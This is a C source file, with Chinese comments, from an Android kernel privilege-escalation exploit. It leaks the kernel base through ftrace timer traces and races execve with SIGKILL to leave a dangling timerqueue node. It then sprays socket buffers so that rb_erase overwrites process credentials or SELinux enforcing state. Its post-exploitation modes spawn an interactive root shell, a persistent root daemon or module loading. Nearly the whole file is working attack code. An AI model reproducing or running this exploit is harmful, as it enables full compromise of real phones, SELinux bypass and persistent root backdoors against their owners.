	 * 【为何以前没触发】这个 prefill 原来只在 fake 模式里建，
	 *   test / ztest / vr / sel 四条路径都是 created=0，
	 *   free_prefill_batch 直接变成空操作。
	 */
	if (!g_prefill_n)
		prefill_timers(PREFILL_TIMERS);
	/* 上一轮如果走了异常返回，poker 可能还活着：这里先清干净，避免累积 */
	kill_pokers();
	if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go)) {
		logf("[-] plant%d pipe failed\n", tag);
		return;
	}
	T = fork();
	if (T < 0) {
		logf("[-] plant%d fork failed\n", tag);
		close(ready_p[0]); close(ready_p[1]);
		close(ack_p[0]); close(ack_p[1]);
		close(tid_p[0]); close(tid_p[1]);
		close(timer_go[0]); close(timer_go[1]);
		return;
	}
	if (T == 0) {
		close(ready_p[0]);
		close(ack_p[1]);
		close(tid_p[0]);
		close(timer_go[1]);
		g_ready_w = ready_p[1];
		g_ack_r = ack_p[0];
		g_tid_w = tid_p[1];
		g_timer_go_r = timer_go[0];
		run_target();
		_exit(115);
	}
	close(ready_p[1]);
	close(ack_p[0]);
	close(tid_p[1]);
	close(timer_go[0]);
	g_timer_go_w = timer_go[1];

	/*
	 * poker 必须现在就开始：它们要在子进程 execve 之前把
	 * exec_update_lock 的读侧压住。ghostkey 也是在 fork 完立刻 fork poker。
	 */
	spawn_pokers(T);

	if (read(ready_p[0], &ch, 1) != 1) {
		logf("[-] plant%d trigger never ready\n", tag);
		kill(T, SIGKILL);
		waitpid(T, NULL, 0);
		close(ready_p[0]); close(ack_p[1]); close(tid_p[0]);
		release_go();
		return;
	}
	close(ready_p[0]);
	trace_start();
	if (write(ack_p[1], "A", 1) != 1)
		logf("[-] ack failed\n");
	close(ack_p[1]);
	if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
		logf("[-] exec tid not received\n");
	close(tid_p[0]);

	/*
	 * 关键窗口：子进程已经建好 4096 个 timer 并卡在 pipe 上，execve 还没发生。
	 * 现在读 trace，V 就是 kept[VICTIM_IDX]。
	 */
	{
		long n = read_cpu(g_cpu, raw, 48u << 20);
		unsigned long long kept[NTIMERS];
		int nrec, nkeep = 0, slab_own = 0;
		unsigned long long base;
		int ns = 0, np = 0;

		nrec = n > 0 ? scan_timer_allocs(raw, (size_t) n, etid, ptrs,
						 NTIMERS, &site0) : 0;
		if (!nrec || !site0) {
			trace_stop();
			kill(T, SIGKILL);
			waitpid(T, NULL, 0);
			release_go();
			logf("[-] plant%d victim not captured (recs=%d)\n", tag,
			     nrec);
			res->retry = 1;
			return;
		}
		base = plant_base(raw, (size_t) n, etid, ptrs, nrec, &ns, &np);
		if (!base)
			base = g_base;
		if (!base || base < 0xffffff0000000000ULL ||
		    base > 0xffffffc000000000ULL) {
			trace_stop();
			kill(T, SIGKILL);
			waitpid(T, NULL, 0);
			release_go();
			logf("[-] plant%d bad base=%#llx ns=%d np=%d\n", tag,
			     base, ns, np);
			res->retry = 1;
			return;
		}
		g_base = base;
		if (site0) {
			g_slide = site0 - STATIC_TIMER_SITE;
			/*
			 * PJA110 port: a target of 0 is a sentinel meaning
			 * "slide-relative kernel-image address of
			 * selinux_state.enforcing".  The slide is only known now
			 * (post-leak), so the resolution has to happen here and
			 * not in sel_mode().  This avoids the linear-map alias
			 * entirely: the alias delta depends on where the
			 * bootloader put the kernel in RAM, which differs per
			 * device, while the image mapping is writable .bss.
			 */
			if (target == 0)
				target = SELINUX_STATE_STATIC + g_slide +
				(unsigned long long) (long long) g_sel_off;
		}
		for (int i = 0; i < nrec; i++)
			if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
				kept[nkeep++] = ptrs[i];
		logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d "
		     "slide=%#llx\n", tag, base, ns, np, nrec, nkeep, g_slide);
		if (nkeep <= VICTIM_IDX) {
			trace_stop();
			kill(T, SIGKILL);
			waitpid(T, NULL, 0);
			release_go();
			logf("[-] plant%d victim index missing (kept=%d)\n",
			     tag, nkeep);
			res->retry = 1;
			return;
		}
		V = kept[VICTIM_IDX];
		for (int i = 0; i < nkeep; i++)
			if ((kept[i] & ~0x1fffULL) == (V & ~0x1fffULL))
				slab_own++;
		pfn = (V - g_base) >> 12;
		slab_pfn = pfn & ~1ULL;
		/*
		 * 硬门禁 2：pfn 必须在物理内存范围内。
		 * base 错一个数，pfn 就是垃圾，后面的 slab_pfn 门禁全部变成“等一个
		 * 永远不会发生的分配” —— 至少那还是安全的 miss；但若凑巧命中，
		 * 拿着错的 pfn 去 reap 就是写飞。所以直接拒绝。
		 */
		if (!pfn_plausible(pfn)) {
			logf("[-] plant%d 拒绝运行：pfn=%#llx 超出物理内存上限"
			     "(MemTotal=%llu KB) -> base=%#llx 不可信\n", tag, pfn,
			     mem_total_kb(), g_base);
			trace_stop();
			kill(T, SIGKILL);
			waitpid(T, NULL, 0);
			release_go();
			return;
		}

		/*
		 * selptr（-t 0）的写值 = slab 页基址，字节 +2 = (page>>16)&0xff；
		 * 内核读 bool 只看 bit0（Clang: ldrb+and #1），偶数会让 initialized=0
		 * （之后 /proc/self/attr/current 返 bare name、policycap 全 0）。
		 * 当页 bit16=0 时直接跳过这轮（此时子进程还卡在 timer_go 上，
		 * kill+waitpid 是干净的正常退出），换下一个 plant 重试。
		 */
		if (mode == 6 && !((V >> 16) & 1ULL)) {
			logf("[-] plant%d selptr: page=%#llx byte2 偶 "
			     "(bit16=0) -> initialized 会为 0，跳过重试\n",
			     tag, V & ~0x1fffULL);
			trace_stop();
			kill(T, SIGKILL);
			waitpid(T, NULL, 0);
			release_go();
			res->retry = 1;
			return;
		}

		{
			size_t off = (size_t) ((V & 0x1fff) + NODE_OFF);

			if (off + (mode == 2 ? 0xb0u : 0x18u) > SOCKBUF) {
				logf("[-] plant%d slot beyond payload (%#zx); "
				     "retryable\n", tag, off);
				trace_stop();
				kill(T, SIGKILL);
				waitpid(T, NULL, 0);
				release_go();
				res->retry = 1;
				return;
			}
		}
		payload = calloc(1, SOCKBUF + PBASE + 16);
		if (!payload) {
			trace_stop();
			kill(T, SIGKILL);
			waitpid(T, NULL, 0);
			release_go();
			return;
		}
		/*
		 * 【2026-11-30 修正】原来这里是 (mode == 2 || mode == 3)，
		 * mode 4 落到了 else 分支 → 实际发出的是 zero payload（pc=0），
		 * rb_erase 于是执行 *(task+0x798) = 0 ⇒ task->cred = NULL
		 * ⇒ 子进程下次 current_cred() 解引用空指针 ⇒ panic。
		 * 这就是 mode 4 每次必死的原因（不是概率问题）。
		 */
		if (mode >= 2 && mode <= 6) {
			unsigned long long slab = V & ~0x1fffULL;
			size_t pb = (size_t) ((V & 0x1000ULL) ? 0x1000 : 0);

			if (g_self_test == 1) {
				/*
				 * 【网格探针（相位对齐版）】
				 *
				 * 网格：每 24 字节写 [pc=0, rb_right=0, rb_left=target]。
				 * rb_erase Case 2 只做一件事：*(target) = pc = 0。
				 * 所以 target 必须指向一个【原本非 0】的字节，否则写不写都一样。
				 *
				 * 前几轮的错误：target = pbase+0x140，而 0x140 %% 24 == 8，
				 * 恰好是某个 cell 的 rb_right（本来就是 0）—— 探针全盲。
				 *
				 * 现在选 rel %% 24 == 0x10 的位置（某个 cell 的 rb_left），
				 * 该处原值是 target（非 0），被写后变 0 → 可观测。
				 */
				size_t rel = pb + 0x10;

				while (rel % 24 != 0x10)
					rel += 8;
				if (rel + 8 > 0x1000)
					rel = 0x10;
				target = (V & ~0xfffULL) + rel;
				build_payload_zero_all(payload + PBASE, target,
						       zero_phase(V));
				res->A = target;
				res->probe_off = (int) rel;
				logf("[test] 网格探针 target=%#llx（rel=%#zx）\n",
				     target, rel);
			} else if (g_layout_tile) {
				build_payload_pages(payload + PBASE, slab, target,
						    (int) (SOCKBUF / 0x1000));
			} else if (mode == 3) {
				build_payload_usernode(payload + PBASE, slab, target);
			} else if (mode == 4) {
				build_payload_gridptr(payload + PBASE, slab, target,
						      zero_phase(V));
			} else if (mode == 5) {
				build_payload_m5(payload + PBASE, slab, target, V,
						 g_m5_task);
			} else if (mode == 6) {
				unsigned long long vnode = V + NODE_OFF;

				build_payload_selptr(payload + PBASE, slab,
						     vnode, target);
				logf("[selptr] value=%#llx vnode=%#llx "
				     "target=%#llx\n", slab, vnode, target);
			} else {
				build_payload_all(payload + PBASE, slab, target);
			}
			logf("[diag] V=%#llx node=%#llx slot=%d credA=%#llx "
			     "credB=%#llx target=%#llx layout=%s\n", V, V + NODE_OFF,
			     (int) ((V & 0x1fffULL) / KITIMER_SIZE),
			     tiled_cred_addr(slab, 0), tiled_cred_addr(slab, 1),
			     target,
			     g_self_test == 1 ? "sentinel" :
			     (g_layout_tile ? "tile" : (mode == 3 ? "usernode" : "slot")));
		} else {
			if (g_self_test == 2)
				target = (V & ~0x1fffULL) + 0x140ULL;
			build_payload_zero_all(payload + PBASE, target, zero_phase(V));
			if (g_self_test == 2)
				*(unsigned long long *) (payload + PBASE + 0x140) =
					0xdeadbeefcafebabeULL;
		}
		logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx "
		     "recs=%d slab_own=%d/31\n", tag, V, V + NODE_OFF, pfn,
		     slab_pfn, nrec, slab_own);
	}

	atomic_store(&g_burst, 0);
	atomic_store(&g_stop_spray, 0);
	atomic_store(&g_spray_bytes, 0);   /* 累计已成功发出的字节，cap 对照用 */
	for (int i = 0; i < SPRAY_THREADS; i++) {
		atomic_store(&g_send_ok[i], 0);
		atomic_store(&g_send_err[i], 0);
		atomic_store(&g_send_bytes[i], 0);
		atomic_store(&g_send_errno[i], 0);
	}
	{
		int per = g_pool_n / SPRAY_THREADS;

		if (per < 1)
			per = 1;
		for (int i = 0; i < SPRAY_THREADS; i++) {
			args[i].payload = payload;
			args[i].sock_first = i * per;
			args[i].sock_count = per;
			args[i].cpu = i;
			args[i].idx = i;
			atomic_store(&g_spray_tids[i], -1);
			pthread_create(&th[i], NULL, spray_thread, &args[i]);
		}
	}
	/* 先把 155 个 prefill timer 释放掉（抬 nr_partial），再放喷洒 */
	free_prefill_batch(155);
	atomic_store(&g_burst, 1);

	if (g_timer_go_w >= 0) {
		if (write(g_timer_go_w, "x", 1) != 1)
			logf("[-] timer go failed\n");
		close(g_timer_go_w);
		g_timer_go_w = -1;
	}

	{
		siginfo_t si;
		int hit = 0;
		long t1;

		if (wait_zombie(T, &si)) {
			atomic_store(&g_stop_spray, 1);
			for (int i = 0; i < SPRAY_THREADS; i++)
				pthread_join(th[i], NULL);
			trace_stop();
			kill_pokers();
			logf("[-] plant%d no zombie; holding child\n", tag);
			g_held++;
			free(payload);
			return;
		}
		logf("[+] plant%d zombie code=%d status=%d\n", tag, si.si_code,
		     si.si_status);
		if (si.si_code != CLD_KILLED) {
			atomic_store(&g_stop_spray, 1);
			for (int i = 0; i < SPRAY_THREADS; i++)
				pthread_join(th[i], NULL);
			trace_stop();
			if (si.si_code == CLD_EXITED) {
				int st = 0;

				waitpid(T, &st, 0);
				logf("[-] plant%d exec succeeded (status=%d); "
				     "retryable\n", tag, si.si_status);
				res->retry = 1;
				free(payload);
				return;
			}
			logf("[-] plant%d reap status not SIGKILL; holding\n",
			     tag);
			g_held++;
			free(payload);
			return;
		}

		/*
		 * 【门判据】
		 *
		 * 到这里已知子进程是被 SIGKILL 杀的，但这有两种完全不同的局面：
		 *   门开：exec_mmap 的 down_write_killable 因 SIGKILL 返回 -EINTR
		 *         -> begin_new_exec 走 goto out -> exit_itimers 被跳过
		 *         -> timerqueue 里留下悬挂节点（脏页已被我们填过）
		 *   门关：exec 已越过 __set_task_comm -> exit_itimers 已跑 -> 树已清
		 *         本轮再怎么喷也不可能写成功，只会把堆搅乱
		 *
		 * 两种都是 CLD_KILLED/9，信号分不出来。唯一硬判据是僵尸的 comm：
		 * 我们的 execve 目标是 /proc/self/exe -> basename "exe"。
		 * comm 不是 "exe" = 还没走到 __set_task_comm = 门开。
		 */
		{
			char cm[64];
			int gate_open = 1;

			if (read_comm(T, cm, sizeof cm) == 0) {
				gate_open = strcmp(cm, "exe") != 0;
				logf("[gate] comm=\"%s\" -> %s\n", cm,
				     gate_open ?
				     "门开" :
				     "门关");
			} else {
				logf("[gate] comm 读不到，按门开处理\n");
			}
			if (!gate_open) {
				atomic_store(&g_stop_spray, 1);
				for (int i = 0; i < SPRAY_THREADS; i++)
					pthread_join(th[i], NULL);
				trace_stop();
				kill_pokers();
				{
					int st = 0;

					waitpid(T, &st, 0);
					logf("[gate] 本轮跳过，status=%#x\n",
					     st);
				}
				res->retry = 1;
				free(payload);
				return;
			}
		}

		t1 = now_ms();
		g_pa_seen = g_pa_ours = g_contain_any = g_contain_ours = 0;
		g_contain_exact = g_exact_ours = 0;
		memset(g_ord, 0, sizeof(g_ord));
		g_cur_slab_pfn = slab_pfn;
		while (!hit && now_ms() - t1 < 15000) {
			for (int cpu = 0; cpu < 8 && !hit; cpu++) {
				long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

				if (m <= 0)
					continue;
				acc_pa(raw, (size_t) m);
				if (scan_page_alloc_ours(raw, (size_t) m,
							 slab_pfn))
					hit = 1;
			}
			if (!hit)
				usleep(50);
		}
		/*
		 * 【关键：hit 之后不能立刻停喷洒】
		 *
		 * mm_page_alloc 每分配一个 order-3（32KB）块只发一次事件，块里有 4 个
		 * 8KB 单元，而我们每发 send 只填满【一个】单元。受害页可能落在块内
		 * 第 1/2/3 个单元，那些单元是靠【后续 send】填的。
		 *
		 * 2026-11-28 实测：hit=1（19ms）后立刻停喷洒 -> 扫描发现命中值
		 * 在每份缓冲里只出现 1 次且恰好是它自己的自指槽位，0x140 永远不会
		 * 出现 -> 说明 erase 写进了从未被我们写过的单元。
		 *
		 * 所以必须等块内其余单元被填满再 reap。参考实现就是这么做的：
		 *   先发满 -> “对上=120 漏=0 → 覆盖完整” -> “reap 开始”
		 */
		if (hit && g_settle_ms > 0) {
			long ts = now_ms();

			logf("[+] plant%d hit -> settle %dms\n",
			     tag, g_settle_ms);
			while (now_ms() - ts < g_settle_ms)
				usleep(1000);
		}
		atomic_store(&g_stop_spray, 1);
		for (int i = 0; i < SPRAY_THREADS; i++)
			pthread_join(th[i], NULL);
		trace_stop();
		for (int cpu = 0; cpu < 8 && !hit; cpu++) {
			long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

			if (m <= 0)
				continue;
			acc_pa(raw, (size_t) m);
			if (scan_page_alloc_ours(raw, (size_t) m, slab_pfn))
				hit = 1;
		}
		logf("[+] plant%d burst hit=%d after %ldms\n", tag, hit,
		     now_ms() - t1);
		{
			long ok = 0, err = 0, bytes = 0;
			int e0 = 0;

			for (int i = 0; i < SPRAY_THREADS; i++) {
				ok += atomic_load(&g_send_ok[i]);
				err += atomic_load(&g_send_err[i]);
				bytes += atomic_load(&g_send_bytes[i]);
				if (!e0)
					e0 = atomic_load(&g_send_errno[i]);
			}
			logf("[spray] socks=%d ok=%ld err=%ld bytes=%ld (%ldMB) "
			     "errno0=%d(%s)\n", g_pool_n, ok, err, bytes,
			     bytes >> 20, e0, e0 ? strerror(e0) : "-");
		}
		if (!hit) {
			logf("[-] plant%d burst 没命中（受害 slab_pfn=%#llx）：\n", tag,
			     slab_pfn);
			report_pa();
			logf("[-] plant%d burst missed; holding zombie\n", tag);
			g_held++;
			free(payload);
			return;
		}

		usleep(1000);
		{
			int st = 0;

			/*
			 * 这一行之后就是 reap，而 rb_erase 就在 reap 里跑。
			 * 日志停在这里 = 死在 cleanup_timers/rb_erase（写飞或树被污染）。
			 * 有这一行才能把“死在 reap”和“死在后面读 /proc”分开。
			 */
			logf("[reap] 即将 reap T\n");
			waitpid(T, &st, 0);
			logf("[+] plant%d reaped status=%#x\n", tag, st);
		}
		/* reap 已完成（悬挂节点就在这一步被 rb_erase），poker 不再需要 */
		kill_pokers();
		res->page = V & ~0x1fffULL;
		res->self_off = (int) ((V & 0x1fffULL) + NODE_OFF) / 0x1000 * 0x1000;
		/*
		 * tile 铺设下，写入值是【V 所在那个 4KB 页】的 cred 地址；
		 * slot 铺设下才是 node 地址。
		 */
		res->A = g_self_test == 1 ? res->A :
			 (mode == 4 ? res->page + M4_PTR_OFF :
			  (mode == 5 ? res->page + m5_pick(V, 0) * KITIMER_SIZE :
			   (g_layout_tile ? tiled_cred_addr(res->page, (V & 0x1000ULL) ? 1 : 0)
					  : V + NODE_OFF)));
		res->ok = 1;
		if (mode == 5) {
			res->m5_vslot = (int) ((V & 0x1fffULL) / KITIMER_SIZE);
			res->m5_pred = (int) (m5_pick(V, 0) * KITIMER_SIZE);
		}
		logf("[+] plant%d write mode=%s target=%#llx\n", tag,
		     mode == 2 ? "fake" : (mode == 6 ? "selptr" :
				   (mode == 4 ? "gridptr" :
				   (mode == 5 ? "m5" : "zero"))),
		     target);
	}

	if (g_self_test == 2) {
		unsigned char *rb = malloc(SOCKBUF + SEND_HEAD);
		int scanned = 0, zeroed = 0, sentinel = 0;

		if (rb) {
			for (int i = 0; i < g_pool_n; i++) {
				ssize_t r;

				while ((r = recv(g_pool[i][1], rb, SOCKBUF + SEND_HEAD,
						 MSG_DONTWAIT)) > 0) {
					unsigned char *p = rb + SEND_HEAD;
					unsigned long long v;

					scanned++;
					if (r < (ssize_t) (SEND_HEAD + 0x148))
						continue;
					v = *(unsigned long long *) (p + 0x140);
					if (v == 0)
						zeroed++;
					else if (v == 0xdeadbeefcafebabeULL)
						sentinel++;
				}
			}
			free(rb);
		}
		logf("[test] scanned=%d zeroed=%d sentinel=%d\n", scanned, zeroed,
		     sentinel);
	} else if (g_self_test) {
		unsigned char *rb = malloc(SOCKBUF + SEND_HEAD);
		int scanned = 0, hits = 0, nval = 0, first_off = -1;
		int zero140 = 0, nz140 = 0, kptr140 = 0, shown = 0;
		unsigned long long v140s[4] = {0, 0, 0, 0};
		size_t pbase = (size_t) res->self_off;  /* V 所在的 4KB 页 */
		int nzeroed = 0;
		/*
		 * 【观测点：PBASE 坐标系下的 slab 内偏移】
		 *
		 * 2026-11-30：之前这里读的是 ${p + 0x140}$，而 $p = rb + pbase$
		 * —— 这是【旧坐标系】（图案从 SEND_HEAD 铺）。改成 PBASE 后，
		 * 必须同步改成 $p = rb + PBASE + pbase$，否则读到的全是 head
		 * 区域的 0（所以 $zero=238450 nonzero=0$ 是假读数，不是好结果）。
		 *
		 * test1 的 target 就写在 slab 偏移 $res->probe_off$ 处，
		 * rb_erase 会把【被删节点的 pc】写进去：
		 *   我们自己的节点   pc = 0              -> 读到 0
		 *   同页别的节点     pc = page+264k+0x78 -> 读到内核指针
		 *   没被碰过         仍是 target 本身
		 */
		size_t obsp = (g_self_test == 1 && res->probe_off > 0) ?
			      (size_t) res->probe_off : (size_t) 0x140;
		int pz = 0, pn = 0;
		unsigned long long pv0 = 0;

		if (rb) {
			for (int i = 0; i < g_pool_n; i++) {
				ssize_t r;

				while ((r = recv(g_pool[i][1], rb, SOCKBUF + SEND_HEAD,
						 MSG_DONTWAIT)) > 0) {
					unsigned char *p = rb + PBASE + pbase;
					ssize_t lim = 0;   /* 网格扫描代替：全扫会把 target 本身也数进去 */

					scanned++;
					/*
					 * 【网格回读：直接量出 node 偏移】
					 * payload 里每个 cell 的 rb_left（+0x10）都是 target（非 0），
					 * 只有真正被 rb_erase 碰到的那个 cell 会变成 0。
					 */
					for (size_t o = 0; o + 0x18 <= (size_t) r; o += 24) {
						if (*(unsigned long long *)
							(rb + o + 0x10) == 0) {
							nzeroed++;
							if (first_off < 0)
								first_off = (int) o;
						}
					}
					(void) p;
					/*
					 * 【全缓冲扫描：直接量出错位量 Δ】
					 *
					 * 之前只在固定偏移 p+0x140 处找 res->A，找不到就报 hits=0，
					 * 但“找不到”有两种因：(a) rb_erase 根本没跑在我们的节点上；
					 * (b) 跑了，但 payload 在页里的落点相对预期平移了 Δ。
					 * 这两种修法完全不同，所以这里把整个缓冲扫一遍，
					 * 找到 res->A 到底出现在 buf 的哪个偏移上。
					 *
					 *   期望：off = SEND_HEAD + 0x140
					 *   Δ = off - (SEND_HEAD + 0x140)
					 *   Δ%24==0  -> ghostkey 的 24 步长铺法仍能命中，
					 *                 而 31 槽位铺法会偏掉
					 */
					for (ssize_t o = 0; o < lim; o += 8) {
						unsigned long long v;

						memcpy(&v, rb + o, 8);
						if (v != res->A)
							continue;
						/*
						 * 排除自指槽：victim slot 的 c[0] 就等于 res->A，
						 * 不排掉会把 payload 本身当成“写入落地”。
						 */
						if (o == (ssize_t) (SEND_HEAD + res->self_off))
							continue;
						nval++;
						if (first_off < 0)
							first_off = (int) o;
					}
					if (r < (ssize_t) (SEND_HEAD + 0x148))
						continue;
					/*
					 * 【关键判据：不依赖“被删的是哪个槽”】
					 *
					 * payload 里每个槽的 pc 都是【自己的 node 地址】（自指），
					 * 所以 rb_erase 写入值 = 被删那个节点的地址。
					 * 若被删的是同页另一个 slot，写入值就是 page+264k+120，
					 * 不等于 res->A —— 用 == res->A 判会漏掉。
					 * 而 0x140 在 payload 里本来就是 0（槽 0 cred 到 0x128 为止），
					 * 所以“变成内核指针”就足以证明 erase 碰到了这一页。
					 */
					{
						unsigned long long v = *(unsigned long long *)
							(p + obsp);

						if (!pz && !pn)
							pv0 = v;
						if (v == 0) {
							pz++;
							zero140++;
						} else {
							pn++;
							nz140++;
							if ((v >> 48) == 0xffffULL) {
								kptr140++;
								if (shown < 4)
									v140s[shown++] = v;
							}
						}
					}
					/*
					 * tile 铺设的写入值是 page+CRED_OFF_T，它不会出现在 0x140
					 * （那里是 tile 的 rb_right=0），所以这个比较是干净的。
					 */
					if (*(unsigned long long *) (p + obsp) ==
					    res->A) {
						hits++;
						if (hits <= 3)
							logf("[test] HIT sock=%d "
							     "uid=%u euid=%u "
							     "caps=%#llx sec=%#llx\n",
							     i,
							     *(unsigned int *) (p + 0x78 + 0x04),
							     *(unsigned int *) (p + 0x78 + 0x14),
							     *(unsigned long long *) (p + 0x78 + 0x38),
							     *(unsigned long long *) (p + 0x78 + 0x78));
					}
				}
			}
			free(rb);
		}
		logf("[test] scanned=%d hits=%d A=%#llx\n", scanned, hits,
		     res->A);
		logf("[test] 0x140: zero=%d nonzero=%d kernel_ptr=%d\n", zero140,
		     nz140, kptr140);
		if (kptr140 > 0) {
			long slot = (long) (((unsigned long long) res->self_off -
					    NODE_OFF) / KITIMER_SIZE);

			logf("[test] 0x140 样例：");
			for (int i = 0; i < shown; i++)
				logf(" %#llx", v140s[i]);
			logf("\n[test] 期望的 slot=%ld (node=%#llx)\n", slot,
			     res->A);
			for (int i = 0; i < shown && i < 2; i++) {
				unsigned long long d = v140s[i] - res->page;

				if (d < 0x2000 && d >= NODE_OFF)
					logf("[test]   %#llx = page+%#llx -> slot %ld\n",
					     v140s[i], d,
					     (long) ((d - NODE_OFF) / KITIMER_SIZE));
			}
			logf("[test] ** 原语成立，只是槽位不同\n");
		}
		logf("[test] 全扫：命中值出现 %d 次  first_off=%d\n", nval,
		     first_off);
		logf("[test] 网格：cell rb_left 变 0 的有 %d 份\n", nzeroed);
		/*
		 * 【2026-11-30：删掉第二个 recv 循环】
		 *
		 * 原来这里又开了一次 recv 把 g_pool 再排一遍——而第一个循环
		 * 已经把缓冲全收完了。所以它永远收到 0 份，打印出
		 * “变 0 的 = 0 份，未变 = 0 份”，却被当成
		 * “** 探针全部未变 -> rb_erase 确实没碰到这个 node” 的结论。
		 * 这是本工程里最贵的一个假判据：它让我们以为原语坏了。
		 * 现在 pz/pn 都在第一个循环里累加，这里只负责判读。
		 */
		logf("[test] 观测点 slab+%#zx: 变0=%d 未变=%d 首值=%#llx\n",
		     obsp, pz, pn, pv0);
		if (pz > 0 && pz == scanned)
			logf("[test] ** 写原语【确认落地】：每份都是我们自己的节点被 erase，target 被写 0\n");
		else if (pz > 0)
			logf("[test] ** 写原语成立，但只有 %d/%d 份被清零\n", pz,
			     scanned);
		else if (pn > 0 && (pv0 >> 48) == 0xffffULL)
			logf("[test] ** 原语成立，但删的是同页别的槽 -> 槽位算错\n");
		else if (pn > 0)
			logf("[test] ** rb_erase 没碰这一页（观测点仍是 target 本身 %#llx）\n",
			     res->A);
		else
			logf("[test] ** 一份都没收到 -> 采样失败\n");
		/*
		 * 【已删】旧代码在这里拿 first_off 反推 NODE_OFF，并算出 Δ=-704。
		 *
		 * first_off 只是网格扫描里第一个“rb_left 读到 0”的位置，而新布局
		 * 下那个位置本来就是 0（它是 rb_right），所以：
		 *   “测到 node 偏移 = 0”、“NODE_OFF=0x78（不一致）”、“Δ=-704”
		 * 全部是同一个 artifact，不是测量结果。真正的判据只有上面那行
		 * 观测点（slab+obsp）的 pz/pn/pv0。
		 */
		(void) nval;
		(void) v140s;
		(void) first_off;
		(void) kptr140;
	}
	free(payload);
}

/* ============================ leak_cred + 子进程握手 ============================ */

/*
 * ============ --post：holder 活过 5 秒之后做哪一步 ============
 *
 * 这五个分叉存在的唯一目的：把“凭证转换”这一个变量从所有其它因素里
 * 拆出来，从而判定 vr.ko 到底挂在哪。
 *
 * 已知的两个事实（都来自实跑）：
 *   A. cred 里 uid/euid/fsuid 被直写成 0，进程连活 5 秒，期间 50 次
 *      nanosleep + write + getuid 全部无恙
 *   B. 一旦调 setresuid(0,0,0)，进程立即消失
 *
 * A 排除了“看 cred 内容”，B 只说明“某个 syscall 被盯”。而 _sys_setresuid
 * 在三个新值都不变时是直接 return 0 的（你那 8 次 setresuid(u,u,u)
 * 在 sites 里产生了 0 条 cred 分配，就是硬证据），探针子进程照样活着。
 * 于是“按 syscall 号杀”也排除了 —— 它盯的是【真的发生了一次 cred 转换】。
 *
 * 而 execve 在 install_exec_creds() 里同样调 commit_creds()。
 * 所以“setresuid 被杀”和“execve 被杀”可能是同一个钩子。
 *
 *   post=exit    _exit(0)                不转换 -> 对照组（同时排除 lmkd/内存回收）
 *   post=lower   setresuid(2000,2000,2000)  转换，但新 cred 不是 0
 *   post=true    execve(/system/bin/true)   转换，与 sh 无关
 *   post=sh      execve(/system/bin/sh)     转换 + 新 cred 仍 0（默认）
 */
/*
 * 默认 post = 直接给一个交互式 root shell（用户 2026-11-30 明确要求）。
 * 其余分叉是验证用的：exit / true / lower / sh(一次性命令)。
 */
enum { P_SH, P_EXIT, P_TRUE, P_LOWER, P_SHELL, P_SETID, P_ROOTD, P_FORKEXEC,
       P_INSMOD, P_THEN };
static int g_post = P_SHELL;
/* pwn / insmod 要加载的 .ko 路径 */
static const char *g_ko_path;
/* insmod 成功之后要 exec 的命令（ksud late-load 等） */
static const char *g_then_cmd;
/* fakeshell：强制 fake_mode 用 mode 2（自指 node + 整块假 cred） */
static int g_fake_md;
/*
 * fakeshell 的 miss 重试次数。
 *
 * 为什么需要它：mode 2 的 rb_erase 写的是 *(task+0x798) = node（一个内核指针）。
 * 万一受害 node 不在我们喷洒的那一页里（约 40%），这个写入会把子进程的 cred
 * 换成野指针，子进程在下一次写管道时被 SELinux 拒绝 -> _exit(132)。
 * 这与零写（pc=0，miss 了只是“没变化”）完全不同：mode 2 的 miss 是破坏性的。
 *
 * 所以必须：(1) 用 (target,target) 签名判定到底落没落;
 *           (2) 没落就杀掉旧 child、换一个新 victim 重来。
 * 旧 child 已经死了，它 task_struct 里那个野 cred 指针随 task 释放，不影响新一轮。
 */
static int g_fake_tries = 3;
#define KSUD_PATH      "/data/local/tmp/ksud"
#define KSUD_LATE_LOAD KSUD_PATH " late-load"
/* --post 是否被显式给出（one 模式靠它决定要不要强改为 exit） */
static int g_post_given;

/* rootd 的实现在文件后半段（main 之前），这里先前置声明 */
#define ROOTD_NAME "pd2304.rootd.98260"
#ifndef TIOCSCTTY
#define TIOCSCTTY 0x540E	/* 所有 Linux arch 都一样，兜底用 */
#endif
static void rootd_run(void);
static int rootd_probe(void);
static pid_t spawn_pinner(pid_t daemon_pid);

static const char *post_name(void)
{
	switch (g_post) {
	case P_EXIT:	return "exit (_exit(0)，不转换)";
	case P_TRUE:	return "true (execve /system/bin/true)";
	case P_LOWER:	return "lower (setresuid 2000，降级)";
	case P_SHELL:	return "shell (execve /system/bin/sh -i，交互式 root shell)";
	case P_SETID:	return "setid (setresuid(0,0,0) 后进 shell，只打 uid 一发)";
	case P_INSMOD:	return "insmod (不 exec，直接用 CAP_SYS_MODULE 加载 .ko)";
	case P_THEN:	return "then (不加载任何 .ko，直接 fork+exec 一条命令)";
	case P_ROOTD:	return "rootd (常驻 root 守护，不 exec，可重复连)";
	case P_FORKEXEC:	return "forkexec (fork 洗出真 cred，子进程再 execve sh -i)";
	default:	return "sh (execve /system/bin/sh)";
	}
}

/*
 * 读自己的 /proc/self/status，取 Uid 四元组与 CapBnd。
 * 返回 0 成功；-1 读不到（SELinux 把 panic_on_warn 都拦了，这个也未必能读）。
 * 这是唯一零成本、零风险的 cred 视角；所有“跳过已改过的字段”都靠它。
 */
static int read_my_ids(int u[4], unsigned long long *bnd)
{
	char buf[4096];
	char *p;
	int fd, n;

	fd = open("/proc/self/status", O_RDONLY);
	if (fd < 0)
		return -1;
	n = (int) read(fd, buf, sizeof buf - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = '\0';
	if (u) {
		u[0] = u[1] = u[2] = u[3] = -1;
		p = strstr(buf, "\nUid:");
		if (p)
			sscanf(p, "\nUid:\t%d\t%d\t%d\t%d",
			       &u[0], &u[1], &u[2], &u[3]);
	}
	if (bnd) {
		*bnd = 0;
		p = strstr(buf, "\nCapBnd:");
		if (p)
			sscanf(p, "\nCapBnd:\t%llx", bnd);
	}
	return 0;
}

/*
 * capcheck：零风险盘点（只读，不写内核）
 *
 * 目的是把“我们到底有什么、没有什么”一次量完，不用猜：
 *   - CapEff 全 64 位（特别是有没有 bit34 CAP_SYSLOG）
 *   - kptr_restrict / perf_event_paranoid / modules_disabled
